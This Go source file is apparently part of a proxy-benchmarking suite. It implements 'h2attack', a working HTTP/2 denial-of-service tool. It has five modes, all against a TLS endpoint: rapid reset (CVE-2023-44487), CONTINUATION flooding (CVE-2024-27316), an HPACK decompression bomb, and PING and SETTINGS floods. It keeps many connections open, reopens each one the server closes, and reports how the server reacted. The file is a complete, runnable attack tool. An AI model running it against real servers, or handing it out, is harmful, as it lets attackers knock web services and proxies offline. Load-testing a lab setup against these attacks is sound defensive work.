// h2attack: HTTP/2 abuse against a TLS endpoint, for the proxy comparison's
// attack category (../README.md, attack.sh). One attack a run on -c
// connections for -d; a connection the server closes is opened again. Prints
// one JSON line: frames and bytes sent, connections opened, how the server
// ended them (GOAWAY, reset, close), and requests it answered.
//
//	h2attack -mode <mode> -target host:port [-c 8] [-d 30s]
//
// Modes:
//
//	rapid-reset   HEADERS then RST_STREAM at once, stream after stream
//	              (CVE-2023-44487)
//	continuation  one HEADERS without END_HEADERS, then CONTINUATION frames
//	              of fresh header fields without end (CVE-2024-27316)
//	hpack         a 4 KiB header put in the dynamic table once, then header
//	              blocks that name it thousands of times (decoding amplifies
//	              each byte about 4,000 times)
//	ping          PING frames, never reading the acknowledgements
//	              (CVE-2019-9512)
//	settings      SETTINGS frames, never reading the acknowledgements
//	              (CVE-2019-9515)
package main

import (
	"bufio"
	"bytes"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"os"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
)

var (
	mode   = flag.String("mode", "rapid-reset", "attack")
	target = flag.String("target", "10.0.0.20:443", "host:port")
	host   = flag.String("host", "bench.test", "TLS server name and :authority")
	path   = flag.String("path", "/1k", "request path")
	conns  = flag.Int("c", 8, "connections")
	dur    = flag.Duration("d", 30*time.Second, "duration")
)

var stats struct {
	frames, bytes, opened, goaways, resets, closed, responses, lifeUs atomic.Int64
}

type counter struct{ w io.Writer }

func (c counter) Write(p []byte) (int, error) {
	n, err := c.w.Write(p)
	stats.bytes.Add(int64(n))
	return n, err
}

// request encodes the request's header fields as never-indexed literals:
// the same bytes every time, leaving the dynamic table alone.
func request(enc *hpack.Encoder, buf *bytes.Buffer) []byte {
	buf.Reset()
	for _, f := range [][2]string{{":method", "GET"}, {":scheme", "https"}, {":authority", *host}, {":path", *path}} {
		enc.WriteField(hpack.HeaderField{Name: f[0], Value: f[1], Sensitive: true})
	}
	return append([]byte(nil), buf.Bytes()...)
}

// attack runs one connection until the deadline or the server ends it.
func attack(deadline time.Time) {
	raw, err := net.DialTimeout("tcp", *target, 5*time.Second)
	if err != nil {
		time.Sleep(100 * time.Millisecond)
		return
	}
	conn := tls.Client(raw, &tls.Config{ServerName: *host, NextProtos: []string{"h2"}, InsecureSkipVerify: true})
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	if err := conn.Handshake(); err != nil || conn.ConnectionState().NegotiatedProtocol != "h2" {
		conn.Close()
		time.Sleep(100 * time.Millisecond)
		return
	}
	conn.SetDeadline(deadline)
	stats.opened.Add(1)
	start := time.Now()
	defer func() { stats.lifeUs.Add(time.Since(start).Microseconds()) }()
	defer conn.Close()

	w := bufio.NewWriterSize(counter{conn}, 64<<10)
	io.WriteString(w, http2.ClientPreface)
	fr := http2.NewFramer(w, conn)
	fr.SetMaxReadFrameSize(1 << 24)
	var mu sync.Mutex // the writer side: the attack and the SETTINGS acks
	write := func(f func() error) error {
		mu.Lock()
		defer mu.Unlock()
		stats.frames.Add(1)
		return f()
	}
	write(func() error { return fr.WriteSettings(http2.Setting{ID: http2.SettingInitialWindowSize, Val: 1 << 30}) })
	w.Flush()

	// Read what the server sends, except in the floods, whose point is not to.
	ended := make(chan struct{})
	if *mode != "ping" && *mode != "settings" {
		go func() {
			defer close(ended)
			for {
				f, err := fr.ReadFrame()
				if err != nil {
					stats.closed.Add(1)
					return
				}
				switch f := f.(type) {
				case *http2.GoAwayFrame:
					stats.goaways.Add(1)
				case *http2.RSTStreamFrame:
					stats.resets.Add(1)
				case *http2.HeadersFrame:
					stats.responses.Add(1)
				case *http2.SettingsFrame:
					if !f.IsAck() {
						write(func() error { return fr.WriteSettingsAck() })
					}
				}
			}
		}()
	}
	done := func() bool {
		select {
		case <-ended:
			return true
		default:
			return time.Now().After(deadline)
		}
	}

	var hbuf bytes.Buffer
	enc := hpack.NewEncoder(&hbuf)
	var err2 error
	switch *mode {
	case "rapid-reset":
		block := request(enc, &hbuf)
		for id := uint32(1); id < 1<<31 && err2 == nil && !done(); id += 2 {
			err2 = write(func() error {
				if err := fr.WriteHeaders(http2.HeadersFrameParam{StreamID: id, BlockFragment: block, EndStream: true, EndHeaders: true}); err != nil {
					return err
				}
				return fr.WriteRSTStream(id, http2.ErrCodeCancel)
			})
			if id%64 == 1 {
				mu.Lock()
				err2 = w.Flush()
				mu.Unlock()
			}
		}
	case "continuation":
		block := request(enc, &hbuf)
		err2 = write(func() error {
			return fr.WriteHeaders(http2.HeadersFrameParam{StreamID: 1, BlockFragment: block, EndStream: true})
		})
		frag := make([]byte, 0, 16<<10)
		for err2 == nil && !done() {
			hbuf.Reset()
			for hbuf.Len() < 16<<10-200 { // fresh names: nothing to index away
				enc.WriteField(hpack.HeaderField{Name: fmt.Sprintf("x-c%d", rand.Int63()), Value: "v", Sensitive: true})
			}
			frag = append(frag[:0], hbuf.Bytes()...)
			err2 = write(func() error { return fr.WriteContinuation(1, false, frag) })
			mu.Lock()
			if err2 == nil {
				err2 = w.Flush()
			}
			mu.Unlock()
		}
	case "hpack":
		// The first block adds x-bomb (4 KiB) to the dynamic table; later ones
		// name it by index (one byte) over and over.
		request(enc, &hbuf)
		enc.WriteField(hpack.HeaderField{Name: "x-bomb", Value: string(bytes.Repeat([]byte("b"), 4000))})
		first := append([]byte(nil), hbuf.Bytes()...)
		var id uint32 = 1
		err2 = write(func() error {
			return fr.WriteHeaders(http2.HeadersFrameParam{StreamID: id, BlockFragment: first, EndStream: true, EndHeaders: true})
		})
		// x-bomb is the only dynamic entry: index 62 (0x80 | 62 = 0xbe).
		refs := bytes.Repeat([]byte{0xbe}, 16000)
		for id = 3; id < 1<<31 && err2 == nil && !done(); id += 2 {
			block := append(request(enc, &hbuf), refs...)
			err2 = write(func() error {
				if err := fr.WriteHeaders(http2.HeadersFrameParam{StreamID: id, BlockFragment: block[:16000], EndStream: true}); err != nil {
					return err
				}
				return fr.WriteContinuation(id, true, block[16000:])
			})
			mu.Lock()
			if err2 == nil {
				err2 = w.Flush()
			}
			mu.Unlock()
		}
	case "ping", "settings":
		var data [8]byte
		for i := 0; err2 == nil && !done(); i++ {
			err2 = write(func() error {
				if *mode == "ping" {
					return fr.WritePing(false, data)
				}
				return fr.WriteSettings(http2.Setting{ID: http2.SettingMaxConcurrentStreams, Val: uint32(100 + i%2)})
			})
			if i%256 == 0 {
				mu.Lock()
				err2 = w.Flush()
				mu.Unlock()
			}
		}
		if err2 != nil {
			stats.closed.Add(1)
		}
	default:
		fmt.Fprintln(os.Stderr, "unknown mode", *mode)
		os.Exit(2)
	}
	mu.Lock()
	w.Flush()
	mu.Unlock()
}

func main() {
	flag.Parse()
	deadline := time.Now().Add(*dur)
	var wg sync.WaitGroup
	for range *conns {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for time.Now().Before(deadline) {
				attack(deadline)
			}
		}()
	}
	wg.Wait()
	opened := stats.opened.Load()
	life := 0.0
	if opened > 0 {
		life = float64(stats.lifeUs.Load()) / float64(opened) / 1e6
	}
	json.NewEncoder(os.Stdout).Encode(map[string]any{
		"attack": *mode, "conns": *conns, "seconds": dur.Seconds(),
		"frames": stats.frames.Load(), "bytes": stats.bytes.Load(), "opened": opened,
		"goaways": stats.goaways.Load(), "resets": stats.resets.Load(), "closed": stats.closed.Load(),
		"responses": stats.responses.Load(), "avg_conn_s": life,
	})
}
